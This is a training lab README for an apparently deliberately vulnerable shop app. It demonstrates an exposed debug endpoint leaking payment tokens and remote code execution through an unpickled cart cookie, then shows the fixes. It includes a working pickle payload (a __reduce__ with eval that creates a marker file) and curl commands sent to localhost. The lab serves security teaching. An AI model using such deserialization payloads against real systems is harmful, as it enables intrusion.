# Lab 06 — Misconfiguration and known vulns

The debug endpoint left on, and a component that runs
whatever it is handed.

## Goal

Prove that the shop's debug page and its cart cookie
are both open doors, then close them.

## The concept, in plain language

Two things are wrong with the shop, and neither one is
a bug in the login or the search:

1. **The debug endpoint is on.** `GET /debug` prints
   the shop's configuration: the database path, the
   session timeout, and every user's payment token.
   Debug pages are useful while you build the shop and
   dangerous the moment it is reachable — and this one
   is reachable by anyone, with no login at all. It got
   left on. That is a security misconfiguration: the
   shop is running with a setting that was never meant
   to leave the developer's laptop.
2. **The cart cookie is unpickled.** The shop stores
   your cart in a cookie, and when the cookie comes
   back it runs `pickle.loads` on it. Unpickling data
   from a visitor is running the visitor's code: a
   pickle payload is not data, it is a program, and the
   shop executes it. In a real shop this hole is usually
   an outdated library with a published CVE — a
   component with a known vulnerability that nobody
   upgraded. Here the same shape is a hand-rolled unsafe
   deserializer, because the lesson is the same either
   way: a component that runs untrusted input has to go,
   and the safe replacement has to take its place.

Both fixes live in `vulnmart/app.py`: the `DEBUG`
flag, and the cart handler in `get_cart`.

## Break it

```bash
python labs/06-misconfiguration/break_it.py
```

The script changes two things in `vulnmart/app.py`:
it flips `DEBUG` on, and the cart handler unpickles
the cookie instead of parsing JSON.

Prove it on the live stack. The debug page, with no
login at all:

```bash
curl -s http://127.0.0.1:8000/debug | python3 -m json.tool | head -20
```

Payment tokens, in the open. Now the cart. Build a
payload — a pickle that creates a marker file, so you
can see it run without harming anything:

```bash
python3 - <<'EOF'
import base64
import pickle

class Marker:
    def __reduce__(self):
        return (
            eval,
            ("(__import__('pathlib').Path('/tmp/pwned').touch(), {'items': []})[1]",),
        )

print(base64.b64encode(pickle.dumps(Marker())).decode())
EOF
```

Send it as the cart cookie:

```bash
PAYLOAD=$(python3 - <<'EOF'
import base64
import pickle

class Marker:
    def __reduce__(self):
        return (
            eval,
            ("(__import__('pathlib').Path('/tmp/pwned').touch(), {'items': []})[1]",),
        )

print(base64.b64encode(pickle.dumps(Marker())).decode())
EOF
)
curl -s -b "cart=$PAYLOAD" http://127.0.0.1:8000/cart
ls -l /tmp/pwned
```

The cart answers 200 — and `/tmp/pwned` exists. The
shop ran your code. (Clean it up: `rm /tmp/pwned`.)

> These payloads are for VulnMart on your own laptop
> only. Never point them at a real site.

## Fix it

Open `vulnmart/app.py`. First, the flag:

```python
DEBUG = False
```

With the flag off, `/debug` answers 404 to everyone.
Debug endpoints belong behind a flag that is off
outside development — and behind authentication even
when it is on.

Second, the cart handler — parse JSON, never unpickle:

```python
try:
    cart = json.loads(raw)
except (ValueError, TypeError):
    return _error(400, "bad_cart", "The cart cookie is not valid JSON")
```

JSON is data. Pickle is code. The fix is to stop
treating the cookie as code: parse it as data, and
reject anything that is not a cart.

In a real shop, the second half of this fix is a
habit, not a line of code: check your dependencies.
An outdated library with a published CVE is the same
hole with a version number on it, and the fix is the
same shape — upgrade the component, or remove it.
`pip-audit` will list the known vulnerabilities in
your installed packages; the wiki's Going Deeper page
shows how.

The rule: **nothing debug ships turned on, and
nothing from a visitor is ever executed as code.**

## Check your work

```bash
python labs/06-misconfiguration/verify.py
```

The checks run against an in-memory store: `/debug`
is 404, a JSON cart works, a pickle cart is refused
and the marker file is never created, and the shop
still works. If you get stuck,
`python labs/06-misconfiguration/fix_it.py` applies
the fix for you.

## What you learned

- A debug endpoint left on is a misconfiguration, and
  misconfiguration is one of the most common ways real
  shops leak.
- Unpickling user input is remote code execution. The
  format matters: JSON is data, pickle is code.
- The real-world version of the second hole is an
  outdated library with a known CVE — same shape,
  same fix: upgrade or remove.
